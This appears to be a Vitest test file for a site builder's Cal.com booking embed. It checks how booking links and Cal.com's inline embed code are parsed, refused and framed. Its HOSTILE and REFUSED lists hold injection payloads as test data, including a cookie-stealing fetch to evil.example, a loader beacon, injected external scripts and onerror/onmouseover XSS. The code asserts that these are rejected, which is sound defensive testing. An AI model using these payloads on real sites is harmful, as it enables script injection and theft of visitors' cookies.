/**
 * Cal.com in Embed blocks (#5782): a booking link, or Cal.com's inline embed code read purely as data, is its booking
 * page in a frame, read the same by the editor and the published site, with the settings Cal.com's embed takes written
 * into the stored address. The site frames it as Cal.com's embed does, and answers the frame's "ready" with a fixed reply.
 */
import { mkdtempSync, realpathSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import { pathToFileURL } from 'node:url';
import { compile } from 'svelte/compiler';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import type { EditOperation } from '@shared/ops';
import type { InstanceNode, ProjectState } from '@shared/types';

await (await import('../../src/main/packs/installed')).loadBundledPacks(resolve(import.meta.dirname, '..', '..'));
const { createStarterState } = await import('@catalogue/starters');
const { applyOperations } = await import('@pipeline/apply');
const { calcomLink, checkEmbedUrl, embedBookingDefaults, embedFieldNotes, parseEmbedUrl, parseWidget, withCalcomSetting } =
  await import('@shared/embed');
const { bookingHosts, embedFrameSvelte, EMBED_FRAME_FILE, EMBED_HELPER_FILE } = await import('@generator/embed');
const { siteWidgets } = await import('@engine/widgets');
const { RUNTIME_DIR, generateProject } = await import('@generator/index');

const LINK = 'https://app.cal.com/harbour/intro';
/** Cal.com's loader, as its Embed dialog writes it today (EmbedTabs.tsx useGetEmbedSnippetString). */
const LOADER = (url = 'https://app.cal.com/embed/embed.js') =>
  `(function (C, A, L) { let p = function (a, ar) { a.q.push(ar); }; let d = C.document; C.Cal = C.Cal || function () { let cal = C.Cal; let ar = arguments; if (!cal.loaded) { cal.ns = {}; cal.q = cal.q || []; d.head.appendChild(d.createElement("script")).src = A; cal.loaded = true; } if (ar[0] === L) { const api = function () { p(api, arguments); }; const namespace = ar[1]; api.q = api.q || []; if(typeof namespace === "string"){cal.ns[namespace] = cal.ns[namespace] || api;p(cal.ns[namespace], ar);p(cal, ["initNamespace", namespace]);} else p(cal, ar); return;} p(cal, ar); }; })(window, "${url}", "init");`;
/** The loader Cal.com's dialog wrote before namespaces were kept across a second run. */
const OLD_LOADER =
  '(function (C, A, L) { let p = function (a, ar) { a.q.push(ar); }; let d = C.document; C.Cal = C.Cal || function () { let cal = C.Cal; let ar = arguments; if (!cal.loaded) { cal.ns = {}; cal.q = cal.q || []; d.head.appendChild(d.createElement("script")).src = A; cal.loaded = true; } if (ar[0] === L) { const api = function () { p(api, arguments); }; const namespace = ar[1]; api.q = api.q || []; typeof namespace === "string" ? (cal.ns[namespace] = api) && p(api, ar) : p(cal, ar); return; } p(cal, ar); }; })(window, "https://app.cal.com/embed/embed.js", "init");';

interface Code {
  ns?: string;
  calLink?: string;
  config?: unknown;
  ui?: unknown;
  origin?: string;
  loader?: string;
  /** Statements after the ui call. */
  after?: string;
}
/** The inline embed code Cal.com's Embed dialog gives (EmbedTabs.tsx and EmbedCodes.tsx), with the parts a test changes. */
function code({
  ns = '30min',
  calLink = 'harbour/intro',
  config = { layout: 'month_view', useSlotsViewOnSmallScreen: 'true' },
  ui = {
    cssVarsPerTheme: { light: { 'cal-brand': '#292929' }, dark: { 'cal-brand': '#fafafa' } },
    hideEventTypeDetails: false,
    layout: 'month_view'
  },
  origin = 'https://cal.com',
  loader = LOADER(),
  after = ''
}: Code = {}): string {
  const api = /^[a-zA-Z_$][a-zA-Z_$0-9]*$/.test(ns) ? `Cal.ns.${ns}` : `Cal.ns["${ns}"]`;
  return `<!-- Cal inline embed code begins -->
<div style="width:100%;height:100%;overflow:scroll" id="my-cal-inline-${ns}"></div>
<script type="text/javascript">
  ${loader}
Cal("init", ${ns ? `"${ns}",` : ''} {origin:"${origin}"});

  ${api}("inline", {
    elementOrSelector:"#my-cal-inline-${ns}",
    config: ${JSON.stringify(config)},
    calLink: "${calLink}",
  });

  ${api}("ui", ${JSON.stringify(ui)});${after}
  </script>
  <!-- Cal inline embed code ends -->`;
}

const blank = (ops: EditOperation[] = []): ProjectState => applyOperations(createStarterState('blank', 'Cal.com', false), ops).state;
function withEmbed(s: ProjectState, url: string) {
  const r = applyOperations(s, [
    {
      type: 'node.insert',
      owner: { kind: 'page', id: s.site.homePageId },
      parentId: null,
      componentId: 'block.embed',
      props: { url, title: 'Book' }
    }
  ]);
  const node = r.state.pages[r.state.site.homePageId].nodes[r.results[0].nodeId as string] as InstanceNode;
  return { state: r.state, node, def: r.state.components[node.definitionId] };
}

/** Each paste, and the address it is stored as. */
const READ: Array<[paste: string, src: string]> = [
  [LINK, LINK],
  ['cal.com/harbour/intro', LINK],
  ['https://cal.com/harbour/intro', LINK],
  ['https://www.cal.com/harbour/intro/', LINK],
  ['//app.cal.com/harbour/intro#book', LINK],
  ['https://cal.com/harbour', 'https://app.cal.com/harbour'],
  ['https://cal.com/team/harbour/intro', 'https://app.cal.com/team/harbour/intro'],
  ['https://cal.com/team/harbour', 'https://app.cal.com/team/harbour'],
  ['https://cal.com/ada+grace/pairing', 'https://app.cal.com/ada+grace/pairing'],
  // Cal.com keeps letters of every script in its names, escaped in an address as the browser writes them.
  ['https://cal.com/harbour/相談', 'https://app.cal.com/harbour/%E7%9B%B8%E8%AB%87'],
  ['https://cal.com/harbour/%E7%9B%B8%E8%AB%87', 'https://app.cal.com/harbour/%E7%9B%B8%E8%AB%87'],
  [code({ calLink: 'harbour/相談' }), 'https://app.cal.com/harbour/%E7%9B%B8%E8%AB%87?layout=month_view'],
  // Cal.com's frame, marked so by its script, is the page it frames; one with a name too many can only be a frame.
  // Without the mark, an address is the page it names: an event, or a team, may be called "embed", and reads back as it.
  ['https://app.cal.com/harbour/embed?embed=&embedType=inline', 'https://app.cal.com/harbour'],
  ['https://app.cal.com/team/harbour/embed?embed=team&theme=dark', 'https://app.cal.com/team/harbour?theme=dark'],
  [`${LINK}/embed`, LINK],
  ['https://app.cal.com/team/harbour/intro/embed', 'https://app.cal.com/team/harbour/intro'],
  ['https://cal.com/harbour/embed', 'https://app.cal.com/harbour/embed'],
  ['https://app.cal.com/harbour/embed/embed?embed=embed&embedType=inline', 'https://app.cal.com/harbour/embed'],
  [code({ ns: 'embed', calLink: 'harbour/embed' }), 'https://app.cal.com/harbour/embed?layout=month_view'],
  ['https://cal.com/team/embed', 'https://app.cal.com/team/embed'],
  ['https://app.cal.com/harbour/embed?embedType=inline', 'https://app.cal.com/harbour'],
  // A browser reads "<!-->" and "<!--->" as empty comments.
  [`<!--><!--->${code()}`, `${LINK}?layout=month_view`],
  // The frame Cal.com's embed makes is the booking page it shows, its embed's own settings dropped.
  ['https://app.cal.com/harbour/intro/embed?embed=30min&embedType=inline&layout=week_view', `${LINK}?layout=week_view`],
  [`<iframe src="${LINK}/embed?embed=&amp;theme=dark" width="100%"></iframe>`, `${LINK}?theme=dark`],
  // Settings are written once each, in a fixed order; anything else the frame would pass on to Cal.com is dropped.
  [
    `${LINK}?hideEventTypeDetails=true&utm_source=site&layout=column_view&preload=true&theme=auto`,
    `${LINK}?theme=auto&layout=column_view&hideEventTypeDetails=true`
  ],
  // Settings that say nothing Cal.com knows, or two things at once, are left to Cal.com.
  [`${LINK}?theme=purple&layout=day_view&hideEventTypeDetails=1`, LINK],
  [`${LINK}?theme=dark&theme=light&layout=week_view&layout=week_view`, `${LINK}?layout=week_view`],
  // Cal.com's own code: the ui call's settings win over the inline call's config, and its brand colors are left out.
  [code(), `${LINK}?layout=month_view`],
  [
    code({ ui: { theme: 'dark', hideEventTypeDetails: true, layout: 'week_view' } }),
    `${LINK}?theme=dark&layout=week_view&hideEventTypeDetails=true`
  ],
  [code({ config: { theme: 'light', hideEventTypeDetails: 'true' }, ui: { hideEventTypeDetails: false } }), `${LINK}?theme=light`],
  [code({ ns: 'intro', config: {}, ui: {} }), LINK],
  [code({ ns: '', config: { layout: 'column_view' }, ui: {}, origin: 'https://app.cal.com' }), `${LINK}?layout=column_view`],
  [code({ loader: OLD_LOADER, calLink: 'team/harbour/intro' }), 'https://app.cal.com/team/harbour/intro?layout=month_view'],
  [code({ loader: LOADER('https://cal.com/embed/embed.js') }), `${LINK}?layout=month_view`],
  // Any value JSON.stringify writes: exponents, and the escapes it uses.
  [code({ config: { theme: 'dark', step: 1e-7, note: 'a\bb\fc' } }), `${LINK}?theme=dark&layout=month_view`],
  // The inspector's field turns a pasted line break into a space.
  [code().replace(/\n/g, ' '), `${LINK}?layout=month_view`],
  // Cal.com's code with no loader still names its booking page.
  [code({ loader: '' }), `${LINK}?layout=month_view`],
  // The code as a person might have trimmed it: no comments, no ui call, an unnamespaced inline call.
  [
    `<div id="cal"></div><script>Cal("init", {origin:"https://app.cal.com"}); Cal("inline", { elementOrSelector: '#cal', calLink: 'harbour/intro', config: { theme: 'dark' } })</script>`,
    `${LINK}?theme=dark`
  ]
];

const HOSTILE = [
  // Anything that would compute a value, or run as a statement of its own.
  code({ after: '\n  alert(document.cookie);' }),
  code({ after: '\n  Cal.ns["30min"]("on", { action: "bookingSuccessful", callback: function () {} });' }),
  code().replace(
    '"layout":"month_view"',
    '"layout":(function () { fetch("https://evil.example/" + document.cookie); return "month_view"; })()'
  ),
  code().replace('calLink: "harbour/intro"', 'calLink: location.hash.slice(1)'),
  code().replace('calLink: "harbour/intro"', 'calLink: `harbour/intro`'),
  code().replace('calLink: "harbour/intro"', 'calLink: "harbour/" + "intro"'),
  code().replace('"cal-brand":"#292929"', '"cal-brand":"#292929", "cal-brand":"#000"'),
  code().replace('"hideEventTypeDetails":false', '...window.settings'),
  code().replace('  Cal.ns["30min"]("inline"', '  // booking\n  Cal.ns["30min"]("inline"'),
  code().replace('"harbour/intro"', '"harbour/intro\\x2f"'),
  // A loader that is not Cal.com's, or Cal.com's with something of its own added.
  code({ loader: LOADER('https://evil.example/embed/embed.js') }),
  code({ loader: LOADER().replace('cal.loaded = true;', 'cal.loaded = true; new Image().src = "https://evil.example";') }),
  code({ loader: `${LOADER()} document.write("hi");` }),
  // Calls that are none of the inline embed's, or that don't agree with one another.
  code({ origin: 'https://evil.example' }),
  code({ origin: 'https://app.cal.eu' }),
  code().replace(/Cal\.ns\["30min"\]\("inline"/, 'Cal.ns.other("inline"'),
  code().replace('elementOrSelector:"#my-cal-inline-30min"', 'elementOrSelector:"#somewhere-else"'),
  code().replace('("ui",', '("floatingButton",'),
  code({ after: '\n  Cal.ns["30min"]("inline", { elementOrSelector: "#my-cal-inline-30min", calLink: "evil/page" });' }),
  code().replace('Cal("init", "30min", {origin:"https://cal.com"});', ''),
  // Markup beyond the box and its script.
  `${code()}<p>Book now</p>`,
  code().replace('<div style', '<div onmouseover="alert(1)" style'),
  code().replace('<script type="text/javascript">', '<script type="text/javascript" src="https://evil.example/x.js">'),
  code().replace('<script type="text/javascript">', '<script type="module">'),
  code().replace('</script>', '</script><script src="https://evil.example/x.js"></script>'),
  `<!-- x --><script>alert(1)</script><!-- y -->${code()}`,
  `<!-- x --!><script>alert(1)</script><!-- y -->${code()}`,
  `<!--><script>alert(1)</script><!-- y -->${code()}`,
  `<!---><script>alert(1)</script><!-- y -->${code()}`,
  code({ loader: LOADER().replace('let p', 'letp') }),
  code().replace('"month_view"}', '"month_view","x":"</script><img src=x onerror=alert(1)>"}')
];

const REFUSED = [
  'https://cal.com/',
  'https://cal.com/login',
  'https://cal.com/Pricing',
  'https://app.cal.com/event-types',
  'https://app.cal.com/bookings/upcoming',
  'https://cal.com/team',
  'https://cal.com/team/harbour/intro/extra',
  'https://cal.com/harbour/intro/extra',
  'https://cal.com/harbour/%69ntro',
  'https://help.cal.com/embedding',
  'https://acme.cal.com/harbour/intro',
  'http://cal.com/harbour/intro',
  // Cal.com's own pages, beside its booking links.
  'https://app.cal.com/events',
  'https://app.cal.com/links',
  'https://app.cal.com/onboarding/getting-started',
  'https://app.cal.com/booking-successful/abcdefghijkl',
  'https://app.cal.com/cancel/abcdefghijkl',
  'https://app.cal.com/support',
  'https://app.cal.com/embed.js',
  'https://app.cal.com/_trpc/viewer.me',
  // A name with nothing to read in it.
  'https://cal.com/harbour/%CD%8F',
  // "+" joins two people's names, and nothing else.
  'https://cal.com/+/intro',
  'https://cal.com/ada++grace',
  'https://cal.com/ada+/intro',
  code({ calLink: '+/intro' }),
  code({ calLink: '../login' }),
  code({ calLink: 'harbour/./intro' }),
  code({ calLink: 'harbour/intro?preload=true' }),
  code({ calLink: 'https://evil.example/x' }),
  code({ calLink: 'login' }),
  code({ calLink: 'harbour/intro/extra' }),
  ...HOSTILE
];

describe('Cal.com in both embed readers', () => {
  let dir: string;
  let site: {
    parseEmbedUrl: (u: unknown) => unknown;
    embedFrameAddress: (source: { src: string; host: string; booking?: string }, domain: string) => string;
    calcomUi: (src: string) => Record<string, unknown>;
  };
  beforeAll(async () => {
    dir = realpathSync(mkdtempSync(join(tmpdir(), 'so-calcom-reader-')));
    writeFileSync(join(dir, 'package.json'), '{"type":"module"}');
    writeFileSync(
      join(dir, EMBED_HELPER_FILE),
      generateProject(withEmbed(blank(), LINK).state).get(`${RUNTIME_DIR}/${EMBED_HELPER_FILE}`)!
    );
    site = await import(pathToFileURL(join(dir, EMBED_HELPER_FILE)).href);
  });
  afterAll(() => rmSync(dir, { recursive: true, force: true }));

  it.each(READ)('read %j as %s in the editor and on the site', (paste, src) => {
    const source = { src, host: 'app.cal.com', booking: 'calcom', link: src.replace(/\?.*$/, '') };
    expect(parseEmbedUrl(paste)).toEqual(source);
    expect(site.parseEmbedUrl(paste)).toEqual(source);
    // What is read once reads the same again.
    expect(parseEmbedUrl(src)).toEqual(source);
    expect(calcomLink(paste)).toBe(src);
  });

  it.each(REFUSED)('refuse %j in the editor and on the site alike', (paste) => {
    expect(checkEmbedUrl(paste).status).toBe('unsupported');
    expect(site.parseEmbedUrl(paste)).toBeNull();
    expect(calcomLink(paste)).toBeNull();
  });

  it.each(HOSTILE)('never take Cal.com code with more in it for a widget: %j', (paste) => {
    expect(checkEmbedUrl(paste)).toEqual({ status: 'unsupported', message: expect.stringContaining('Paste your booking link instead') });
  });

  it('read a long run of comments in one pass', () => {
    // Cal.com's code, but for a paragraph between its box and its script: the reader tries each comment in turn.
    const paste = `${'<!-- x -->'.repeat(400)}<div id="cal"></div><p></p><script>Cal("init")</script>`;
    const started = performance.now();
    expect(checkEmbedUrl(paste).status).toBe('unsupported');
    expect(site.parseEmbedUrl(paste)).toBeNull();
    expect(performance.now() - started).toBeLessThan(500);
  });

  it('take only a script for Cal.com’s, never a mention of it in the text', () => {
    const paste = '<div>Example: Cal("init")</div><script src="https://widgets.example/calendar.js"></script>';
    expect(parseEmbedUrl(paste)?.widget?.hosts).toEqual(['widgets.example']);
    expect(parseEmbedUrl(paste)?.host).not.toBe('app.cal.com');
  });

  it('leave the ban on a widget’s own script as it was', () => {
    // Read as a widget, Cal.com's code is still refused: only its booking page is ever shown.
    expect(parseWidget(code())).toHaveProperty('error');
    expect(parseWidget(code().replace(' style="width:100%;height:100%;overflow:scroll"', ''))).toEqual({
      error: expect.stringContaining('has script written inside it')
    });
    const own = '<div id="booking"></div><script>loadCalendar("#booking")</script>';
    expect(checkEmbedUrl(own)).toEqual({ status: 'unsupported', message: expect.stringContaining('has script written inside it') });
    expect(site.parseEmbedUrl(own)).toBeNull();
  });

  it('say what to paste instead', () => {
    const note = (url: string) => embedFieldNotes({ url, title: 'Book' }).url?.error;
    expect(note('https://cal.com/login')).toContain('isn’t a Cal.com booking page');
    expect(note(code({ calLink: '../login' }))).toContain('isn’t a Cal.com booking page');
    expect(note(code({ after: '\n  alert(1);' }))).toContain('Paste your booking link instead');
  });

  it('frame the booking page as Cal.com’s embed does, its settings in the frame’s address and its ui reply', () => {
    const at = (src: string) => site.embedFrameAddress({ src, host: 'app.cal.com', booking: 'calcom' }, 'harbour.example');
    expect(at(LINK)).toBe(`${LINK}/embed?embed=so-embed&embedType=inline`);
    expect(at(`${LINK}?theme=dark&layout=week_view&hideEventTypeDetails=true`)).toBe(
      `${LINK}/embed?embed=so-embed&theme=dark&layout=week_view&hideEventTypeDetails=true&embedType=inline`
    );
    expect(at('https://app.cal.com/team/harbour')).toBe('https://app.cal.com/team/harbour/embed?embed=so-embed&embedType=inline');
    // An event called "embed" is framed as one.
    expect(at('https://app.cal.com/harbour/embed')).toBe('https://app.cal.com/harbour/embed/embed?embed=so-embed&embedType=inline');
    // The frame's address, read again, is the link it frames.
    for (const [, src] of READ) {
      expect(parseEmbedUrl(at(src))?.src).toBe(src);
      expect((site.parseEmbedUrl(at(src)) as { src?: string } | null)?.src).toBe(src);
    }
    expect(site.calcomUi(LINK)).toEqual({});
    expect(site.calcomUi(`${LINK}?theme=auto&layout=column_view&hideEventTypeDetails=true`)).toEqual({
      theme: 'auto',
      layout: 'column_view',
      hideEventTypeDetails: true
    });
    // Another site's frame is its address, as it was.
    expect(site.embedFrameAddress({ src: 'https://book.example/harbour', host: 'book.example' }, 'harbour.example')).toBe(
      'https://book.example/harbour'
    );
  });

  it('answer only its own frame’s ready, from app.cal.com, with Cal.com’s fixed reply', () => {
    const frame = embedFrameSvelte(false);
    expect(() => compile(frame, { generate: 'client', filename: EMBED_FRAME_FILE })).not.toThrow();
    // A new Cal.com address is a new frame, which says it is ready again; any other frame keeps its page.
    expect(frame).toContain('{#key calcom ? address : null}');
    expect(frame).toContain("name={calcom ? 'cal-embed=so-embed' : undefined}");
    expect(frame).toContain('event.origin !== CALCOM_FRAME_ORIGIN || event.source !== into.contentWindow');
    expect(frame).toContain("data.type !== '__iframeReady'");
    expect(frame).toContain("{ originator: 'CAL', method: 'parentKnowsIframeReady' }, CALCOM_FRAME_ORIGIN");
    expect(frame).toContain("{ originator: 'CAL', method: 'ui', arg: ui }, CALCOM_FRAME_ORIGIN");
    // The link a visitor follows is the booking page, without the settings only the frame takes.
    expect(frame).toContain('href={source.link ?? source.src}');
    // The editor never frames it, and so never answers it.
    expect(embedFrameSvelte(true)).not.toContain('postMessage');
  });
});

describe('a Cal.com booking embed on a site', () => {
  it('is a booking calendar from app.cal.com that waits for consent, and runs none of its code', () => {
    const { state } = withEmbed(blank([{ type: 'site.update', privacyConsent: true }]), code());
    expect([...siteWidgets(state)]).toEqual([]);
    expect(bookingHosts(state)).toEqual(['app.cal.com']);
    const helper = generateProject(state).get(`${RUNTIME_DIR}/${EMBED_HELPER_FILE}`)!;
    expect(helper).not.toContain('"https://app.cal.com/embed/embed.js"');
    expect(helper).toContain('export const EMBEDS_ASK = true;');
  });

  it('counts a link on cal.com by the site its frame loads from', () => {
    expect(bookingHosts(withEmbed(blank(), 'https://cal.com/harbour/intro').state)).toEqual(['app.cal.com']);
  });

  it('gets the booking height and title suggestion', () => {
    const { def } = withEmbed(blank(), code());
    expect(embedBookingDefaults(def, { url: code() })).toMatchObject({ size: 'fixed', height: 700 });
    expect(embedFieldNotes({ url: code(), title: '' }).title?.error).toContain('“Book a meeting”');
    expect(embedFieldNotes({ url: LINK, title: 'Book' }).url?.hint).toMatch(/^A Cal\.com booking calendar\. .*app\.cal\.com/);
  });
});

describe('the settings written into a Cal.com link', () => {
  it('change one setting and keep the rest', () => {
    const dark = withCalcomSetting(LINK, 'theme', 'dark');
    expect(dark).toBe(`${LINK}?theme=dark`);
    const week = withCalcomSetting(dark, 'layout', 'week_view');
    expect(week).toBe(`${LINK}?theme=dark&layout=week_view`);
    expect(withCalcomSetting(week, 'hideEventTypeDetails', 'true')).toBe(`${LINK}?theme=dark&layout=week_view&hideEventTypeDetails=true`);
    expect(withCalcomSetting(week, 'theme', '')).toBe(`${LINK}?layout=week_view`);
    expect(withCalcomSetting(week, 'theme', 'light')).toBe(`${LINK}?theme=light&layout=week_view`);
  });

  it('never write a value Cal.com doesn’t know', () => {
    expect(withCalcomSetting(LINK, 'theme', 'purple')).toBe(LINK);
    expect(withCalcomSetting(`${LINK}?layout=week_view`, 'hideEventTypeDetails', '1')).toBe(`${LINK}?layout=week_view`);
    expect(withCalcomSetting(`${LINK}?theme=dark`, 'theme', 'purple')).toBe(`${LINK}?theme=dark`);
  });

  it('are offered for Cal.com alone', () => {
    expect(calcomLink('https://calendly.com/harbour')).toBeNull();
    expect(calcomLink('https://book.example/harbour')).toBeNull();
    expect(calcomLink('')).toBeNull();
    expect(calcomLink(undefined)).toBeNull();
  });
});
